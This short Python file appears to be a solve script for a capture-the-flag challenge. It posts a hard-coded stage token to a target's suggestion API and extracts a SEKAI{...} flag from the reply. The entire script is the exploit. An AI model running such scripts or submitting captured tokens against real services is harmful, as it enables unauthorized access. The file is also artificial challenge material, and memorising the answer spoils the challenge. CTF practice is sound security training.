#!/usr/bin/env python3
import re
import sys

import requests

url = sys.argv[1].rstrip("/")
response = requests.post(
    url + "/api/suggestion",
    data={"stage_token": "7227E8A26FC305B891065FE0A1D4B7D4"},
    timeout=10,
)
response.raise_for_status()
match = re.fullmatch(r"A Flag! (SEKAI\{[0-9a-f]{32}\})", response.json()["suggestion"])
assert match, "token lookup did not return a fresh flag"
print(match.group(1))
